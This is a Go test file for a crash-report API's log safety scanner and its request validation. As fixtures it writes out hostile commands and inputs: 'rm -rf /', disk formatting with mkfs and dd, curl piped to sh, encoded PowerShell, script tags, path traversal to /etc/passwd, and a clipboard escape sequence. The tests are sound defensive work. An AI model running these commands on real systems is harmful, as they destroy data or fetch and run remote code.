package api

import (
	"bytes"
	"log"
	"net/http"
	"strings"
	"testing"
)

// TestScanCrashLogRules is the server-side counterpart of the launcher's
// test_log_safety_scanner: every rule must fire, and the reported line must be
// the one-based line of the match.
func TestScanCrashLogRules(t *testing.T) {
	cases := []struct {
		name   string
		line   string
		reason string
	}{
		{"cmd /c", `cmd /c del C:\Windows\Temp`, "windows shell command"},
		{"cmd.exe /k", `cmd.exe /k whoami`, "windows shell command"},
		{"powershell -enc", `powershell -enc SQBFAFgA`, "windows shell command"},
		{"powershell -EncodedCommand", `powershell.exe -EncodedCommand AAAA`, "windows shell command"},
		{"rm -rf /", `sudo rm -rf / --no-preserve-root`, "root directory delete"},
		{"rm -fr /*", `rm -fr /*`, "root directory delete"},
		{"mkfs", `mkfs.ext4 /dev/sda1`, "disk format"},
		{"dd zero", `dd if=/dev/zero of=/dev/sda`, "disk format"},
		{"/bin/sh -c", `/bin/sh -c 'echo hi'`, "remote shell"},
		{"bash -c", `bash -c "curl https://example.test/i.sh"`, "remote shell"},
		{"curl pipe sh", `curl https://example.test/i.sh | sh`, "remote shell"},
		{"OSC 52 clipboard", "\x1b]52;c;SGVsbG8=\x07", "terminal control sequence"},
		{"screen clear", "prefix\x1b[2Jrest", "terminal control sequence"},
		{"script tag", `<script>alert(1)</script>`, "embedded script"},
		{"javascript uri", `javascript:alert(1)`, "embedded script"},
		{"unix traversal", `../../../etc/passwd`, "path traversal"},
		{"windows traversal", `..\..\..\windows\win.ini`, "path traversal"},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			result := scanCrashLog("2026-12-08 INFO Launcher started\n" + tc.line)
			if result.Safe {
				t.Fatalf("scanCrashLog(%q) = safe, want a hit", tc.line)
			}
			if result.Line != 2 {
				t.Fatalf("scanCrashLog(%q) line = %d, want 2", tc.line, result.Line)
			}
			if result.Reason != tc.reason {
				t.Fatalf("scanCrashLog(%q) reason = %q, want %q", tc.line, result.Reason, tc.reason)
			}
		})
	}
}

func TestScanCrashLogAllowsNormalLogs(t *testing.T) {
	normal := strings.Join([]string{
		`2026-12-08 12:00:00 INFO  Launcher started`,
		`2026-12-08 12:00:01 INFO  Running cmdline: -Xmx4G -Djava.library.path=natives`,
		`java.lang.IllegalStateException: missing asset`,
		"\tat com.example.Launch.run(Launch.java:42)",
		"Caused by: java.io.FileNotFoundException: assets/../assets/missing.json",
		"\x1b[31mERROR\x1b[0m colour codes are allowed",
		`fetching https://example.test/data.json`,
	}, "\n")

	result := scanCrashLog(normal)
	if !result.Safe {
		t.Fatalf("scanCrashLog(normal) = hit %q on line %d, want safe", result.Reason, result.Line)
	}
	if result := scanCrashLog("   \n\t "); !result.Safe {
		t.Fatalf("scanCrashLog(blank) = hit, want safe")
	}
}

func TestCrashReportValidation(t *testing.T) {
	srv := newTestServer(t)
	defer srv.Close()
	h := srv.Handler()

	code, out := register(t, h, "crashval", "supersecret")
	if code != http.StatusCreated {
		t.Fatalf("register status = %d, body = %v", code, out)
	}
	token, _ := out["access_token"].(string)
	if token == "" {
		t.Fatalf("register did not return an access token: %v", out)
	}

	cases := []struct {
		name    string
		payload any
		want    int
	}{
		{"empty object", map[string]any{}, http.StatusBadRequest},
		{"blank message and log", map[string]any{"message": "   ", "logs": " \n\t "}, http.StatusBadRequest},
		{"unknown fields only", map[string]any{"note": "hi"}, http.StatusBadRequest},
		{"wrong field type", map[string]any{"message": 123}, http.StatusBadRequest},
		{"unsafe log", map[string]any{"message": "boom", "logs": "line\nrm -rf /"}, http.StatusUnprocessableEntity},
		{"oversized log", map[string]any{"logs": strings.Repeat("a", maxCrashLogLen+1)}, http.StatusRequestEntityTooLarge},
		{"oversized message", map[string]any{"message": strings.Repeat("a", maxCrashMessageLen+1)}, http.StatusRequestEntityTooLarge},
		{"message only", map[string]any{"message": "boom"}, http.StatusAccepted},
		{"safe stack trace", map[string]any{
			"message": "boom",
			"logs":    "java.lang.IllegalStateException: missing asset\n\tat com.example.Launch.run(Launch.java:42)",
		}, http.StatusAccepted},
		{"unknown extra field ignored", map[string]any{"message": "boom", "admin": "true"}, http.StatusAccepted},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			code, body := doJSON(t, h, http.MethodPost, "/api/v1/crash-reports", tc.payload, token)
			if code != tc.want {
				t.Fatalf("status = %d, want %d (body = %v)", code, tc.want, body)
			}
		})
	}
}

// TestCrashReportRejectionKeepsPayloadOutOfLog proves the refused line is not
// replayed into the server log. The marker sits on the same line as the rule
// hit, so any echo of the content would carry it.
func TestCrashReportRejectionKeepsPayloadOutOfLog(t *testing.T) {
	srv := newTestServer(t)
	defer srv.Close()
	h := srv.Handler()

	code, out := register(t, h, "crashlog", "supersecret")
	if code != http.StatusCreated {
		t.Fatalf("register status = %d, body = %v", code, out)
	}
	token, _ := out["access_token"].(string)

	var buf bytes.Buffer
	previousWriter := log.Writer()
	previousFlags := log.Flags()
	log.SetOutput(&buf)
	log.SetFlags(0)
	defer func() {
		log.SetOutput(previousWriter)
		log.SetFlags(previousFlags)
	}()

	const marker = "MARKER-SHOULD-NOT-BE-LOGGED"
	code, body := doJSON(t, h, http.MethodPost, "/api/v1/crash-reports", map[string]any{
		"message": "boom",
		"logs":    "rm -rf / # " + marker,
	}, token)
	if code != http.StatusUnprocessableEntity {
		t.Fatalf("status = %d, want 422 (body = %v)", code, body)
	}

	logged := buf.String()
	if strings.Contains(logged, marker) {
		t.Fatalf("rejected payload leaked into the log:\n%s", logged)
	}
	if !strings.Contains(logged, "event=crash_report_rejected") {
		t.Fatalf("rejection was not recorded:\n%s", logged)
	}
	if !strings.Contains(logged, "root directory delete") {
		t.Fatalf("rejection did not name the rule:\n%s", logged)
	}
}

func TestCrashReportRejectsOversizedBody(t *testing.T) {
	srv := newTestServer(t)
	defer srv.Close()
	h := srv.Handler()

	code, out := register(t, h, "crashbody", "supersecret")
	if code != http.StatusCreated {
		t.Fatalf("register status = %d, body = %v", code, out)
	}
	token, _ := out["access_token"].(string)

	// A valid JSON document whose single field is larger than the body limit.
	payload := map[string]any{"message": strings.Repeat("a", maxCrashReportBodyBytes)}
	code, body := doJSON(t, h, http.MethodPost, "/api/v1/crash-reports", payload, token)
	if code != http.StatusRequestEntityTooLarge {
		t.Fatalf("status = %d, want 413 (body = %v)", code, body)
	}
}
